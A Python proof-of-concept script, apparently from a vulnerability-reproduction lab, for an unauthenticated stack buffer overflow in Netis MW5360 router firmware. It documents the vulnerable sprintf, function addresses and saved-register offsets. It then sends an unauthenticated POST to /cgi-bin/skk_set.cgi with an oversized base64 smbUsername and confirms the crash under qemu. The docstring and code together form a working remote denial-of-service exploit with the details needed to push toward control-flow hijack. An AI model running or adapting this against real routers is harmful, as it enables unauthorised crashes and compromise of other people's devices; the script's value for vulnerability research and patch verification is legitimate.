#!/usr/bin/env python3
"""VULN-mw5360-83 - Netis Systems MW5360 V1.0.1.7563 unauthenticated stack buffer
overflow via the MIB field smbUsername, in cscripts samba.sh createSambaAccount
(CWE-121).

Vendor /bin/script/*.sh are symlinks to the vendor ELF /bin/script/cscripts
(MIPS32-LE, uClibc, 173 KB).  The unauth skk_set action `smb_set` writes the
samba MIB fields and runs /bin/script/samba.sh, whose call_samba (0x41de68)
calls createSambaAccount (0x41dd20) with smbUsername (oid 0x1ca, 32-byte
string) and smbPassword (oid 0x1cb).

createSambaAccount first does (0x41dde0):

    sprintf(buf_fp_0x2c, "%s::0:0:%s:/:/bin/sh", username, username);

`buf_fp_0x2c` is a 0x28-byte local stack buffer; the saved $ra sits at
$fp+0x54 (offset 0x28 from buf) and the saved argument pointers at
$fp+0x58/$fp+0x5c (offset 0x2c).  The formatted string is 2*len(username)+16
characters, so any username longer than 11 bytes overwrites the saved $ra and
(from 13 bytes) the argument pointers.  The full 31-byte username is accepted
(smbUsername field is 32 bytes, base64-decoded by loop_setTbl) and produces a
78-byte string -> stack smashing.

The PoC proves it dynamically: a 7-byte benign username lets samba.sh finish
without a signal; a 31-byte username ("A"*31) makes qemu-mipsel report
"uncaught target signal 11 (Segmentation fault) - core dumped" while running
the very same vendor script.  After the overflow the process dies before the
smbpasswd command; the impact demonstrated here is a remote crash/denial of
service (the overwritten saved $ra is attacker-influenced, so further control-
flow exploitation in a no-ASLR lab is plausible but not attempted here).

Setter: unauthenticated POST /cgi-bin/skk_set.cgi with
smb_set=1&smbEnabled=1&smbAccount=1&smbUsername=base64(username)  (no Cookie;
skk_get routerState returns login_flag=0).

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/samba.sh cannot be
executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel binfmt magic
requires 0), so the PoC invokes the same vendor script directly:

    docker exec <container> /hostbin/busybox timeout 12 \
        /qemu-mipsel-static /bin/script/samba.sh

Checks (all must hold for PASS):
  1. no session: skk_get routerState login_flag=0;
  2. control: benign smbUsername=smbuser -> ["SUCCESS"], samba.sh runs to
     completion with no signal (no "signal 11" / "Segmentation fault");
  3. skk_get reflects smbUsername == base64("A"*31) (field really is oid 0x1ca);
  4. trigger: smb_set writes the 31-byte username, then samba.sh crashes with
     qemu "uncaught target signal 11 (Segmentation fault) - core dumped".
"""
import argparse
import base64
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
SCRIPT = "/bin/script/samba.sh"
QEMU = "/qemu-mipsel-static"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def payload():
    """31 bytes: 2*31+16 = 78-byte sprintf output into the 0x28-byte stack buffer."""
    return "A" * 31


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_samba(container):
    """Lab workaround: run the vendor script under qemu-mipsel-static."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "12",
                            QEMU, SCRIPT], capture_output=True, timeout=60)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def post_smb(base, username):
    body = urllib.parse.urlencode({"smb_set": "1", "smbEnabled": "1", "smbAccount": "1",
                                   "smbUsername": base64.b64encode(username.encode()).decode()}).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def crashed(out):
    o = out.lower()
    return ("signal 11" in o) or ("segmentation fault" in o) or ("core dumped" in o)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    print("target=%s nonce=%s" % (base, n or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # 1) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 2) control: benign 7-byte username -> samba.sh completes without a signal
    st, body = post_smb(base, "smbuser")
    rc, sout = run_samba(container)
    checks.add("control: benign smbUsername=smbuser -> samba.sh runs with no signal",
               st == 200 and "SUCCESS" in body and not crashed(sout),
               "HTTP %d body=%r tail=%r" % (st, body.strip()[:40], sout[-160:]))

    # 3) readback: 31-byte payload stored in MIB oid 0x1ca
    pl = payload()
    b64pl = base64.b64encode(pl.encode()).decode()
    st, body = post_smb(base, pl)
    st2, body2 = http_request(base + "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0")
    checks.add("smbUsername in MIB equals base64(31 x A) (skk_get)",
               st == 200 and "SUCCESS" in body and ('"smbUsername":"' + b64pl + '"') in body2,
               "HTTP %d b64=%s" % (st, b64pl))

    # 4) trigger: run samba.sh -> sprintf overflow -> qemu signal 11
    rc, sout = run_samba(container)
    print("samba.sh output tail: %r" % sout[-240:])
    checks.add("trigger: 31-byte smbUsername overflows the stack buffer -> qemu signal 11",
               crashed(sout), "tail=%r" % (sout[-200:],))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s smb_set=1&smbUsername=base64('A'*31) wrote MIB oid 0x1ca; cscripts samba.sh "
          "createSambaAccount 0x41dd20 sprintf(\"%%s::0:0:%%s:/:/bin/sh\") into the 0x28-byte stack buffer at "
          "$fp+0x2c overwrote the saved $ra: qemu reports uncaught target signal 11, while benign smbuser "
          "completes cleanly; login_flag=0" % SET_PATH)
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
